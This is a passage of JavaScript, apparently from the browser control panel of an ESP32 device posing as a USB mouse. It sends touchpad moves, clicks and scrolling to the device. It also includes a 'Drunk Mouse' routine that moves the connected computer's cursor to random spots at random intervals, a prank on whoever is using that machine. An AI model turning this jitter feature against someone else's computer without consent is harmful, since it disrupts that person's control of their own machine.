    pad.addEventListener('touchstart', e => {
      e.preventDefault();
      mouseLastX = e.touches[0].clientX;
      mouseLastY = e.touches[0].clientY;
      if (muDrawMode === 'draw') {
        deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `hold=left` });
        muDrawHeld = true;
      }
    }, { passive: false });

    pad.addEventListener('touchmove', e => {
      e.preventDefault();
      if (mouseThrottle) return;
      const dx = Math.round((e.touches[0].clientX - mouseLastX) * 1.5);
      const dy = Math.round((e.touches[0].clientY - mouseLastY) * 1.5);
      mouseLastX = e.touches[0].clientX;
      mouseLastY = e.touches[0].clientY;

      if (dx !== 0 || dy !== 0) {
        deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `x=${dx}&y=${dy}` });
        mouseThrottle = setTimeout(() => { mouseThrottle = null; }, 40);
      }
    }, { passive: false });
    
    pad.addEventListener('touchend', e => {
      e.preventDefault();
      if (e.touches.length === 0 && muDrawHeld) {
        deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `release=left` });
        muDrawHeld = false;
      }
    }, { passive: false });
  });
}

// ─── Drunk Mouse ───
let muDrunkTimeout = null;
function muStartDrunk() {
  if (muDrunkTimeout) return;
  $('mu-drunk-start').disabled = true;
  $('mu-drunk-stop').disabled = false;
  $('mu-drunk-icon').style.opacity = '1';
  
  function triggerDrunk() {
    let jx = (Math.random() - 0.5) * 150;
    let jy = (Math.random() - 0.5) * 150;
    deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `x=${Math.round(jx)}&y=${Math.round(jy)}` });
    
    let baseDelay = parseInt($('mu-drunk-speed').value) || 10000;
    let nextDelay = baseDelay + (Math.random() * (baseDelay / 2)); // Add up to 50% randomness
    muDrunkTimeout = setTimeout(triggerDrunk, nextDelay);
  }
  triggerDrunk();
}

function muStopDrunk() {
  if (muDrunkTimeout) clearTimeout(muDrunkTimeout);
  muDrunkTimeout = null;
  $('mu-drunk-start').disabled = false;
  $('mu-drunk-stop').disabled = true;
  $('mu-drunk-icon').style.opacity = '0.3';
}

// ─── Auto Scroller ───
let muScrollInterval = null;
function muStartScroll() {
  if (muScrollInterval) return;
  $('mu-scroll-start').disabled = true;
  $('mu-scroll-stop').disabled = false;
  
  // Set interval to a safer 250ms for ESP32 network stack, and change the scroll amount instead
  muScrollInterval = setInterval(() => {
    let speedAmt = parseInt($('mu-scroll-speed').value) || 3;
    let dir = parseInt($('mu-scroll-dir').value) || -1;
    let scrollVal = speedAmt * dir;
    deviceFetch('/mouse', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `scroll=${scrollVal}` });
  }, 250);
}
function muStopScroll() {
  if (muScrollInterval) clearInterval(muScrollInterval);
  muScrollInterval = null;
  $('mu-scroll-start').disabled = false;
  $('mu-scroll-stop').disabled = true;
}
